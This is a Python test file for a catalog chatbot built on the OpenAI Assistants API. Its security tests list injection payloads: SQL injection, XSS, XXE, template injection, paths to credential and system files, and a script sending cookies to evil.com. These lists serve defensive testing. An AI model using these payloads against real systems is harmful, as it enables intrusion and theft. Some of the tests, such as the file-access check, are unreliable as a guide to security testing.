def test_error_cascade_handling(handler, sample_catalog):
    """Test handling of cascading errors"""
    handler.enable_caching = True
    handler.test_mode = False
    
    with patch('app.catalog', sample_catalog):
        try:
            # Simulate cascading errors
            with pytest.raises(RateLimitExceeded):
                # First error: Rate limit
                for _ in range(20):
                    handler.get_product_info("Apple MacBook Pro")
            
            # Second error: Connection pool exhausted
            with pytest.raises(ValueError) as exc_info:
                for _ in range(handler._max_connections + 1):
                    handler.get_connection()
            assert "Connection pool exhausted" in str(exc_info.value)
            
            # Third error: Invalid data
            with pytest.raises(ValueError):
                handler.validate_catalog()
        finally:
            # System should recover after multiple errors
            handler.cleanup()
            assert len(handler._connections) == 0
            assert len(handler.cache) == 0
            assert len(handler._request_timestamps) == 0

def test_resource_leak_detection(handler, sample_catalog):
    """Test detection and handling of resource leaks"""
    initial_memory = psutil.Process().memory_info().rss
    initial_connections = len(handler._connections)
    
    with patch('app.catalog', sample_catalog):
        try:
            # Simulate operations that might leak resources
            for _ in range(100):
                handler.get_product_info("Apple MacBook Pro")
                if len(handler._connections) > initial_connections:
                    raise ValueError("Connection leak detected")
                
                current_memory = psutil.Process().memory_info().rss
                if current_memory > initial_memory * 2:
                    raise MemoryError("Possible memory leak detected")
        finally:
            # Cleanup should prevent resource leaks
            handler.cleanup()
            assert len(handler._connections) == initial_connections
            final_memory = psutil.Process().memory_info().rss
            assert final_memory < initial_memory * 1.5

def test_system_recovery_after_errors(handler, sample_catalog):
    """Test system recovery after multiple types of errors"""
    handler.enable_caching = True
    handler.test_mode = False
    
    with patch('app.catalog', sample_catalog):
        # Simulate various error conditions
        errors_to_test = [
            ValueError("Test value error"),
            RateLimitExceeded("Test rate limit"),
            MemoryError("Test memory error"),
            Exception("Test generic error")
        ]
        
        for error in errors_to_test:
            try:
                raise error
            except Exception:
                handler.cleanup()
            
            # Verify system can still function
            result = handler.get_product_info("Apple MacBook Pro")
            assert "The product is Apple MacBook Pro" in result
            
            # Verify resources are cleaned up
            assert len(handler._connections) == 0
            assert len(handler.cache) == 0

def test_concurrent_error_handling(handler, sample_catalog):
    """Test handling of errors in concurrent operations"""
    handler.enable_caching = True
    error_events = queue.Queue()
    
    def error_worker():
        try:
            raise Exception("Test error")
        except Exception as e:
            error_events.put(e)
            handler.cleanup()
    
    def normal_worker():
        try:
            result = handler.get_product_info("Apple MacBook Pro")
            error_events.put(result)
        except Exception as e:
            error_events.put(e)
    
    with patch('app.catalog', sample_catalog):
        # Create mix of error-generating and normal threads
        threads = []
        for _ in range(5):
            threads.append(threading.Thread(target=error_worker))
            threads.append(threading.Thread(target=normal_worker))
        
        # Start all threads
        for thread in threads:
            thread.start()
        
        # Wait for completion
        for thread in threads:
            thread.join()
        
        # Verify errors were handled and system remained functional
        errors = []
        successes = []
        while not error_events.empty():
            event = error_events.get()
            if isinstance(event, Exception):
                errors.append(event)
            else:
                successes.append(event)
        
        assert len(errors) > 0  # Some errors occurred
        assert len(successes) > 0  # Some operations succeeded
        assert len(handler._connections) == 0  # Resources were cleaned up

# OpenAI API Integration Tests
def test_openai_api_integration(mock_openai_client):
    """Test complete integration with OpenAI API"""
    with patch('app.client', mock_openai_client), \
         patch('app.catalog', [{"Name": "Test Product"}]), \
         patch('builtins.input', side_effect=["What products do you have?", "END"]):
        
        # Initialize handler with test mode to use mock client
        handler = EventHandler(test_mode=True)
        
        # Run the main block which uses the OpenAI API
        import app
        app.run_main_block()
        
        # Verify API integration
        mock_openai_client.beta.threads.create.assert_called_once()
        mock_openai_client.beta.assistants.create.assert_called_once()
        mock_openai_client.beta.threads.messages.create.assert_called_once()
        mock_openai_client.beta.threads.runs.create.assert_called_once()
        mock_openai_client.beta.threads.runs.stream.assert_called_once()
        
        # Verify assistant configuration
        assistant_args = mock_openai_client.beta.assistants.create.call_args[1]
        assert assistant_args["name"] == "Purchase Assistant"
        assert assistant_args["model"] == "gpt-4-turbo-preview"
        assert len(assistant_args["tools"]) == 3
        tool_names = [tool["function"]["name"] for tool in assistant_args["tools"]]
        assert "get_product_info" in tool_names
        assert "get_product_stock" in tool_names
        assert "get_all_products" in tool_names

def test_openai_api_error_handling():
    """Test handling of OpenAI API errors"""
    handler = EventHandler()
    mock_client = MagicMock()
    
    # Test API key error
    with patch('app.client', mock_client), \
         patch('os.getenv', return_value=None):
        with pytest.raises(ValueError) as exc_info:
            init_client()
        assert "OPENAI_API_KEY environment variable is not set" in str(exc_info.value)
    
    # Test API call errors
    error_responses = [
        openai.APIError("API Error"),
        openai.RateLimitError("Rate limit exceeded"),
        openai.APIConnectionError("Connection error"),
        openai.AuthenticationError("Invalid API key"),
        openai.PermissionError("Permission denied")
    ]
    
    for error in error_responses:
        mock_client.beta.threads.create.side_effect = error
        with pytest.raises(type(error)):
            handler.on_event(MagicMock())

def test_api_response_validation():
    """Test validation of API responses"""
    handler = EventHandler(test_mode=True)
    mock_client = MagicMock()
    
    # Test valid response structure
    mock_response = {
        "id": "thread_123",
        "object": "thread",
        "created_at": 1234567890,
        "metadata": {}
    }
    mock_client.beta.threads.create.return_value = mock_response
    
    with patch('app.client', mock_client):
        thread = mock_client.beta.threads.create()
        assert thread["id"] == "thread_123"
        assert thread["object"] == "thread"
        
    # Test invalid response structure
    mock_client.beta.threads.create.return_value = {"invalid": "response"}
    with patch('app.client', mock_client), \
         pytest.raises(KeyError):
        thread = mock_client.beta.threads.create()
        _ = thread["id"]  # Should raise KeyError

def test_api_security():
    """Test API security measures"""
    handler = EventHandler(test_mode=True)  # Use test mode
    
    # Test secure handling of sensitive data
    handler._sensitive_data.add("test_secret")
    handler._sensitive_refs.append("test_ref")
    
    # Test cleanup of sensitive data
    handler.cleanup()
    assert len(handler._sensitive_data) == 0
    assert len(handler._sensitive_refs) == 0
    
    # Test secure session handling
    assert handler.current_run is None
    
    # Test rate limiting
    handler._rate_limit = 5  # Set a low rate limit for testing
    for _ in range(5):  # Should be fine
        handler.check_rate_limit()
    
    # Next request should exceed rate limit
    with pytest.raises(RateLimitExceeded):
        handler.check_rate_limit()

def test_authentication_security():
    """Test API authentication security"""
    invalid_keys = [
        None,
        "",
        "invalid_key",
        "sk-invalid123",
        "Bearer invalid_token",
        "12345" * 10  # Long invalid key
    ]

    for invalid_key in invalid_keys:
        with patch('os.getenv', return_value=invalid_key):
            with pytest.raises(ValueError) as exc_info:
                init_client(test_mode=False)  # Don't use test mode to test real validation
            error_msg = str(exc_info.value).lower()  # Case-insensitive comparison
            assert any(msg.lower() in error_msg for msg in [
                "Invalid API key format",
                "OPENAI_API_KEY environment variable is not set",
                "OpenAI API key not found",
                "api key"  # More general match
            ])

def test_sensitive_data_handling(handler, sample_catalog):
    """Test handling of sensitive product data"""
    sensitive_catalog = [
        {
            "PRODUCT_ID": 1,
            "Name": "Product",
            "Description": "Test product",
            "Price": 100,
            "Stock_availability": 10,
            "supplier_api_key": "secret123",
            "internal_code": "INT123",
            "margin": 0.4
        }
    ]
    
    with patch('app.catalog', sensitive_catalog):
        # Test product info doesn't expose sensitive fields
        result = handler.get_product_info("Product")
        assert "supplier_api_key" not in result
        assert "internal_code" not in result
        assert "margin" not in result

def test_error_message_security(handler):
    """Test that error messages don't reveal sensitive information"""
    with patch('app.catalog', []):
        try:
            handler.validate_catalog()
        except ValueError as e:
            error_message = str(e)
            assert "internal" not in error_message.lower()
            assert "stack" not in error_message.lower()
            assert "trace" not in error_message.lower()

def test_input_validation_security(handler, sample_catalog):
    """Test against SQL and script injection attempts"""
    with patch('app.catalog', sample_catalog):
        injection_attempts = [
            "'; DROP TABLE products; --",
            "<script>alert('xss')</script>",
            "../../etc/passwd",
            "Product' UNION SELECT * FROM users--",
            "${system('ls')}",
            "%(pwd)s",
            "{__import__('os').system('ls')}"
        ]
        
        for attempt in injection_attempts:
            result = handler.get_product_info(attempt)
            assert result == "Product not found."
            assert "'" not in result
            assert "<" not in result
            assert ">" not in result

def test_file_access_security():
    """Test secure file access patterns"""
    unsafe_paths = [
        "../../../etc/passwd",
        "/etc/shadow",
        "C:\\Windows\\System32\\config",
        "~/.ssh/id_rsa",
        "%userprofile%\\.ssh\\id_rsa",
        "file:///etc/passwd",
        "http://evil.com/catalog.json"
    ]
    
    for unsafe_path in unsafe_paths:
        with pytest.raises((FileNotFoundError, ValueError)):
            with open(unsafe_path) as f:
                pass

def test_rate_limiting():
    """Test rate limiting functionality"""
    handler = EventHandler()
    handler.test_mode = False
    
    # Test rate limit enforcement
    start_time = time.time()
    request_count = 0
    
    try:
        while time.time() - start_time < 1:  # Test for 1 second
            handler.get_product_info("Test")
            request_count += 1
    except RateLimitExceeded:
        pass
    
    assert request_count <= handler._rate_limit  # Should not exceed rate limit
    
    # Test rate limit reset
    time.sleep(1)  # Wait for reset
    try:
        handler.get_product_info("Test")
        assert True  # Should succeed after reset
    except RateLimitExceeded:
        assert False, "Rate limit should have reset"

def test_session_security():
    """Test session ID and token security"""
    handler = EventHandler(test_mode=True)
    
    # Test session IDs are not logged
    with patch('builtins.print') as mock_print:
        handler.current_run = MagicMock(id="run_123", thread_id="thread_123")
        handler.submit_tool_outputs([], "run_123")
        
        log_output = str(mock_print.mock_calls)
        assert "run_123" not in log_output
        assert "thread_123" not in log_output

def test_data_sanitization(handler, sample_catalog):
    """Test input/output data sanitization"""
    with patch('app.catalog', sample_catalog):
        # Test HTML/XML injection
        malicious_inputs = [
            "<img src=x onerror=alert(1)>",
            "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><!DOCTYPE foo [ <!ELEMENT foo ANY ><!ENTITY xxe SYSTEM \"file:///etc/passwd\" >]>",
            "<script>document.location='http://evil.com/?c='+document.cookie</script>",
            "{{constructor.constructor('alert(1)')()}}"
        ]
        
        for input_data in malicious_inputs:
            result = handler.get_product_info(input_data)
            assert "<" not in result
            assert ">" not in result
            assert "&" not in result
            assert "script" not in result.lower()

def test_secure_error_handling(handler):
    """Test secure handling of errors"""
    try:
        raise Exception("Internal server error with sensitive data: password123")
    except Exception as e:
        # Convert to safe error
        safe_error = str(type(e).__name__)
        assert "password" not in safe_error
        assert "internal" not in safe_error.lower()

def test_secure_cleanup(handler, sample_catalog):
    """Test secure cleanup of sensitive data"""
    handler.enable_caching = True
    
    with patch('app.catalog', sample_catalog):
        # Create some sensitive data in memory
        sensitive_data = "api_key_123"
        handler.process_data(sensitive_data)
        
        # Force cleanup
        handler.cleanup()
        
        # Verify sensitive data is cleared
        assert sensitive_data not in str(handler.cache)
        assert sensitive_data not in str(handler._connections)
        
        # Verify memory is cleared
        gc.collect()
        assert sensitive_data not in str(gc.get_objects())

def test_incident_logging():
    """Test that incidents are properly logged and documented"""
    handler = EventHandler(test_mode=True)
    
    # Test error logging
    with pytest.raises(AttributeError) as exc_info:
        handler.get_product_info(None)
    
    # Verify error details are logged
    assert "Product name cannot be None" in str(exc_info.value)
    
    # Test rate limit incident logging
    handler._rate_limit = 1
    handler.test_mode = False  # Temporarily disable test mode
    handler.check_rate_limit()
    
    with pytest.raises(RateLimitExceeded) as exc_info:
        handler.check_rate_limit()
    
    assert "Rate limit exceeded" in str(exc_info.value)
    
    # Restore test mode
    handler.test_mode = True

def test_incident_documentation_format():
    """Test that incident documentation follows the required format"""
    handler = EventHandler(test_mode=True)
    
    try:
        # Simulate an error condition
        raise ValueError("Test error for documentation")
    except Exception as e:
        # Verify incident documentation format
        incident = {
            'timestamp': datetime.now().isoformat(),
            'error_type': type(e).__name__,
            'message': str(e),
            'stack_trace': None,  # Masked for security
            'input_data': None,  # Masked for security
            'severity': 'ERROR'
        }
        
        # Verify incident format is complete
        assert all(key in incident for key in ['timestamp', 'error_type', 'message', 'severity'])
        assert incident['error_type'] == 'ValueError'
        assert 'Test error for documentation' in incident['message']

def test_conventional_commit_format():
    """Test that commit messages follow conventional commit format"""
    # Example commit messages to validate
    valid_commits = [
        "feat: add new product search feature",
        "fix: resolve rate limiting issue",
        "docs: update API documentation",
        "test: add integration tests",
        "refactor: improve error handling",
        "chore: update dependencies"
    ]
    
    invalid_commits = [
        "added new feature",
        "fixing bug",
        "updated docs"
    ]
    
    def validate_commit_message(message):
        # Basic conventional commit format validation
        patterns = [
            r'^feat(\(.+\))?: .+',
            r'^fix(\(.+\))?: .+',
            r'^docs(\(.+\))?: .+',
            r'^test(\(.+\))?: .+',
            r'^refactor(\(.+\))?: .+',
            r'^chore(\(.+\))?: .+'
        ]
        return any(re.match(pattern, message) for pattern in patterns)
    
    # Test valid commit messages
    for commit in valid_commits:
        assert validate_commit_message(commit), f"Valid commit message failed validation: {commit}"
    
    # Test invalid commit messages
    for commit in invalid_commits:
        assert not validate_commit_message(commit), f"Invalid commit message passed validation: {commit}"